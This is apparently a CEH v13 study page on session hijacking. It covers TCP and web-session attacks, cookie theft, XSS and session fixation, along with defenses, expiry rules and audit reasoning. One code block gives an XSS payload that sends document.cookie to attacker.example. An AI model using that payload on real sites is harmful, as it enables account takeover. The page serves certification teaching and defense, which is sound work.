---
title: "CEH v13: Session Hijacking"
date: 2025-01-01
lastmod: 2026-12-31
toc: true
draft: false
description: "Master session hijacking for the EC-Council Certified Ethical Hacker (CEH v13) exam. Learn TCP hijacking, cookie theft, session fixation, XSS token theft, and session security defenses."
genre: ["EC-Council CEH Course", "Ethical Hacking", "Penetration Testing", "Offensive Security", "Cybersecurity", "Network Security", "Security Testing", "Hacking Techniques", "CEH Certification", "Information Security"]
tags: ["CEH", "CEH v13", "ethical hacking", "EC-Council", "penetration testing", "session hijacking", "offensive security", "cybersecurity", "hacking", "security testing"]
cover: "/img/cover/ceh-v13-session-hijacking-techniques.webp"
coverAlt: "An illustration of a hacker in a dark workspace, using a laptop. Glowing screens show network connections and abstract data packets with neon blue, green, and purple accents."
coverCaption: "Master Session Hijacking for the CEH v13 Exam"
---

[Click Here to Return To the Certified Ethical Hacker (CEH v13) Course Page](/ceh-start/)

**Session Hijacking** takes over authenticated sessions in the **EC-Council CEH v13** course. This module covers network-level and application-level hijacking and the controls that stop it. *Test session attacks only against applications inside your authorized scope.*

Once a user logs in, the server tracks them with a session token. If you steal or predict that token, you act as the user without ever knowing their password.

## Network vs. Application Hijacking

You attack the session at two levels.

| Level | Target | Example |
|-------|--------|---------|
| **Network** | TCP connection | Sequence number prediction |
| **Application** | Web session token | Cookie theft, fixation |

**TCP session hijacking** predicts or guesses sequence numbers to inject packets into an established connection, often after a man-in-the-middle position from the [Sniffing module](/ceh/sniffing/).

## Stealing Web Session Tokens

Web apps store session state in cookies, which makes the cookie the prize.

- **Cookie theft** captures the session cookie over an unencrypted link or through malware.
- **Cross-site scripting (XSS)** runs script in the victim's browser to read and send the token.
- **Session fixation** forces a known session ID on a victim, then reuses it after they log in.

```javascript
// XSS payload that exfiltrates a session cookie
new Image().src = "https://attacker.example/c?" + document.cookie;
```

Tools like **Hamster** and **Ferret** capture and replay session cookies from sniffed traffic.

## Defenses

You protect sessions with cookie hygiene and transport security.

- Set the **HttpOnly** flag so scripts cannot read cookies.
- Set the **Secure** flag so cookies travel only over HTTPS.
- **Regenerate session IDs** after login to defeat fixation.
- **Enforce HTTPS** everywhere and apply short session timeouts.

*Regenerating the session ID at login is the single most effective fix for fixation.*

## What should logout invalidate?

A user signs out of a shared workstation. The browser erases its cookie, yet the session service still lists the session as active. **Server-side invalidation** closes the gap for a centrally stored session. For self-contained access tokens, review expiry, revocation support, and refresh-token policy separately.

**HttpOnly** prevents direct script access to a cookie. A browser still attaches eligible cookies to requests initiated by page scripts. *Check the authorization decision on each sensitive action, even after a successful sign-in.*

The [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html) explains how to **expire a server session** and log lifecycle events without storing raw session identifiers.

**Check which session limit expires first.** A fictional service allows 15 minutes of inactivity and eight hours of total session time. A session begins at 08:00 and records its latest activity at 15:58. The absolute limit expires at 16:00, before the idle deadline of 16:13. Require fresh authentication and record the reason for expiration. [OWASP session expiration guidance](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)

## Separate a network observation from application session reuse

A network-level session hijacking finding concerns unauthorized control or use of an established communication path. An application session finding concerns reuse of an authenticated web session. Compare network path and transport records with server-side session issuance, use and revocation. A new source address alone gives no proof of either finding, especially during an approved failover.

## Verify the session effect in the application audit {#verify-the-session-effect}

A supplied tool summary labels an event as session hijacking. The application audit shows that an earlier session was revoked. After revocation, the gateway recorded a request from that account. The application denied the request and recorded no protected read for its correlation ID.

**Worked decision.** Report the post-revocation request and denial. Keep unauthorized access unconfirmed for this request. Compare original application and identity records across the full incident window before attributing other activity. Use the correlation ID, timestamps, and source label in the ticket. Keep session secrets out of the evidence handoff.

## Next Steps

Learn to slip past defenses in [Evading IDS, Firewalls, and Honeypots](/ceh/evading-ids-firewalls-honeypots/). Revisit availability attacks in [Denial-of-Service](/ceh/denial-of-service/). Return to the [Certified Ethical Hacker (CEH v13) Course](/ceh-start/).
